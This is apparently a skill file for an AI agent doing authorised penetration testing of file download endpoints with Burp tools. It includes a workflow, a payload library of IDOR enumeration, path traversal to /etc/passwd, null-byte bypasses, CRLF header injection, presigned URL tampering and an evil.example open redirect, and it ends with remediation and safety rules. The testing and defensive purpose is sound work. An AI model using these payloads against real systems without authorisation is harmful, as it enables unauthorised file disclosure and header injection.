---
skill: insecure-file-download
name: Insecure File Download Testing
version: 1.0.0
category: file
severity: high
owasp: [A01:2021]
cwe: [CWE-22, CWE-639, CWE-200]
tags: [vapt, file, download, idor, traversal]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents, url_encode]
inputs: [target, download_endpoints, test_user_a, test_user_b, file_ids]
outputs: [findings.json, poc/, evidence/]
---

# Insecure File Download

## Purpose
Detect flaws in download endpoints — IDOR (access other users' files),
path traversal (download arbitrary server files), filename injection
(Content-Disposition), and open redirect in download links.

## When to Use
- Any endpoint serving files to users.
- `?file=`, `?download=`, `?attachment=`, `?doc=`, `?id=`
- `/files/<id>`, `/download/<id>`, `/attachments/<filename>`
- Presigned URL generation endpoints
- Export endpoints

## Preconditions & Signals
- Download endpoint returns file content.
- File ID / filename in URL.
- Presigned URL issued by API.
- `Content-Disposition: attachment; filename=...` header.

## Agent Workflow
1. **Enumerate download endpoints** — via `get_proxy_history` +
   `get_sitemap`. Look for:
   - Download URLs
   - Presigned URL endpoints
   - Export endpoints
   - Attachment endpoints
   - File viewers
2. **Baseline** — download a file you own. Note:
   - URL pattern (ID, filename, token)
   - Content-Disposition
   - Content-Type
   - File content
3. **Test IDOR** — modify ID to another user's file:
   - If numeric ID, increment
   - If UUID, try other user's known UUID
   - If filename, try path traversal (`80`)
4. **Test path traversal** — `?file=../../../etc/passwd` (cross-ref `80`)
5. **Test filename injection in Content-Disposition** — manipulate
   filename to inject CRLF (cross-ref `05-crlf-injection`)
6. **Test presigned URL** — does it expire? Does it work for other
   users' files?
7. **Test direct file access** — `/uploads/private.pdf` without
   download endpoint — is it public?
8. **Test symlink follow** — upload symlink (if upload exists) → download
   through link.
9. **Confirm**:
   - IDOR: download other user's file
   - Traversal: read `/etc/passwd`
   - CRLF: inject headers into Content-Disposition
10. **Evidence** — request, response headers, file content.

## Payload Library

**IDOR on download**
```
GET /download?file_id=1
GET /download?file_id=2
GET /download?file_id=3
...
```
(Increment to enumerate — cap at reasonable N.)

**UUID guess / leak**
```
Look for UUIDs of other users in:
- List endpoints
- XHR responses
- Referer headers
- Shared links
- Error messages
```

**Path traversal in filename**
```
GET /download?file=../../../../etc/passwd
GET /download?file=../../../../etc/hostname
GET /download?file=../../../var/log/apache2/access.log
GET /download?file=..%2f..%2f..%2fetc/passwd
GET /download?file=....//....//etc/passwd
```

**Path traversal in path**
```
GET /files/../../etc/passwd
GET /files/..%2f..%2fetc/passwd
GET /files/%2e%2e%2f%2e%2e%2fetc/passwd
GET /files/....//....//etc/passwd
GET /files/..;/..;/etc/passwd
```

**Null byte extension bypass**
```
GET /download?file=../../etc/passwd%00.jpg
GET /download?file=../../etc/passwd%00.pdf
```

**Absolute path**
```
GET /download?file=/etc/passwd
GET /download?file=file:///etc/passwd
```

**Content-Disposition injection**
```
GET /download?file=test.txt%0d%0aX-Injected:%201
GET /download?filename=test.txt%0d%0aContent-Length:%200
```
(CRLF in filename → new header in response. Cross-ref
`05-crlf-injection`.)

**Filename with path in Content-Disposition**
```
GET /download?file=../../../etc/passwd
Response:
  Content-Disposition: attachment; filename="passwd"
```
(If `filename` reflects attacker path → CRLF injection.)

**Presigned URL testing**
```
1. Generate presigned URL for file you own.
2. Inspect URL: signature, expiry, file key.
3. Try file key of another user.
4. Try modifying expiry.
5. Try deleting signature.
6. Try accessing after expiry.
```

**Direct file access (no auth)**
```
GET /uploads/private.pdf
GET /files/123/secret.pdf
GET /static/backup.zip
```
(If 200 without auth → misconfigured storage.)

**Symlink follow**
```
1. Upload symlink → `/etc/passwd` (if upload allows).
2. Download via `?file=symlink`.
3. If server follows → `/etc/passwd` content.
```

**ZIP download (contents enumeration)**
```
Download archive; inspect names for hidden files.
```

**Directory listing on file path**
```
GET /files/ → 200 with listing?
GET /uploads/ → 200 with listing?
```

**Range request to leak partial file**
```
GET /download?file=../../etc/passwd
Range: bytes=0-100
```
(If server supports Range + traversal → partial read.)

**Download endpoint with file name from header**
```http
GET /download HTTP/1.1
X-Filename: ../../etc/passwd
```

**Download via POST**
```http
POST /download HTTP/1.1
Content-Type: application/json

{"file_id": 2}
```

**Filename vs ID confusion**
```
GET /download?file=other_user_file.pdf
GET /download?id=2&filename=other_user_file.pdf
```

**`Content-Type` reflects file type**
```
GET /download?file=evil.html
Response:
  Content-Type: text/html
```
(If attacker can upload HTML and download it as `text/html` → stored
XSS via download.)

**Content-Disposition reflects upload filename**
```
GET /download?file=evil.html
Response:
  Content-Disposition: attachment; filename="evil.html"
```
(If `inline` → browser renders HTML → stored XSS.)

**Presigned URL leak via Referer**
```
1. User clicks download link with presigned URL.
2. Page loads external resource.
3. Referer contains presigned URL → leaked.
```

**Presigned URL expired**
```
1. Generate presigned URL.
2. Wait for expiry (query `X-Amz-Expires` param or similar).
3. Access → still works? → weak expiry.
```

**Presigned URL without signature**
```
Remove `?X-Amz-Signature=...` or `?sig=...`.
Access → still works? → signature not enforced.
```

**Presigned URL tampering**
```
Change file key in URL → access other file?
```

**Direct S3 URL**
```
https://bucket.s3.amazonaws.com/key
```
(Public bucket → direct access.)

**Download + open redirect**
```
GET /download?file=test.txt&redirect=https://evil.example
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Other user's file downloaded via ID | IDOR on download |
| `/etc/passwd` returned | Traversal via download |
| CRLF in response header via filename | Header injection |
| Presigned URL works for other user | IDOR |
| Presigned URL not expired | Weak expiry |
| Direct `/uploads/...` accessible without auth | Misconfigured storage |
| Directory listing | Enumeration |
| HTML download rendered as HTML | Stored XSS |

## False Positives
- Endpoint is public (public download).
- File is shared/public.
- Content-Disposition is `attachment` — file downloaded, not rendered.
- Presigned URL is signed with short expiry (works but safe).
- WAF blocks.

## Burp MCP Hooks
- `get_proxy_history` for download endpoints.
- `send_http1_request` for each variation.
- `set_active_editor_contents` for Repeater.
- `url_encode` for encoding.

## Reporting
Endpoint, technique (IDOR / traversal / CRLF / misconfig), payload,
file content, impact (data disclosure / stored XSS), CVSS.

## Remediation
- Authorise object ownership on every download.
- Use opaque IDs (UUID) — not primary defense, but reduces enumeration.
- Canonicalise paths; verify containment.
- Do not accept paths in filename param.
- Use presigned URLs with strict scope + expiry.
- Enforce presigned URL validation.
- Serve with `Content-Disposition: attachment` for non-image content.
- `Content-Type: application/octet-stream` for untrusted files.
- `X-Content-Type-Options: nosniff`.
- Do not reflect filename in Content-Disposition (or sanitise).
- Public storage access → deny (bucket policy).
- Authorise before signing presigned URLs.

## Safety & Rules
- Authorized scope only.
- Use test accounts (user A, user B).
- Do not access real user files.
- Read only canary files (`/etc/passwd`); do not read secrets.
- Do not exfiltrate PII.
- Stop at proof.
- Log every request.

## References
- OWASP: "Insecure Direct Object Reference"
- CWE-22 / CWE-639 / CWE-200
- PortSwigger: "IDOR"
- OWASP WSTG: "Testing for IDOR"

## Card

```markdown
---
skill: insecure-file-download
card: true
full: full/85-insecure-file-download.md
severity: high
---
# Insecure File Download — Card

## Purpose
Download endpoints — IDOR (access other users' files), traversal,
CRLF injection, misconfigured storage.

## Load when
- `?file=`, `?download=`, `?attachment=`, `/files/<id>`
- Presigned URL endpoints
- Export endpoints

## Signals
- Endpoint returns file content
- File ID / filename in URL
- `Content-Disposition` header reflects filename

## Top payloads
| Goal | Payload |
|---|---|
| IDOR | `?file_id=2` (other user) |
| Traversal | `?file=../../../../etc/passwd` |
| Path in URL | `/files/../../etc/passwd` |
| CRLF | `?filename=test.txt%0d%0aX-Injected:1` |
| Direct | `GET /uploads/private.pdf` (no auth) |

## MCP tools
`send_http1_request`, `url_encode`, `set_active_editor_contents`,
`get_proxy_history`.

## Confirmed when
- Other user's file downloaded → IDOR
- `/etc/passwd` returned → traversal
- Injected header in response → CRLF

## Load full skill for
- Presigned URL testing
- Multi-technique chains
- Storage misconfiguration checks

## Cross-refs
- Traversal → `80` · LFI → `81`
- CRLF → `05` · Arbitrary read → `83`
- Sensitive exposure → `88`
```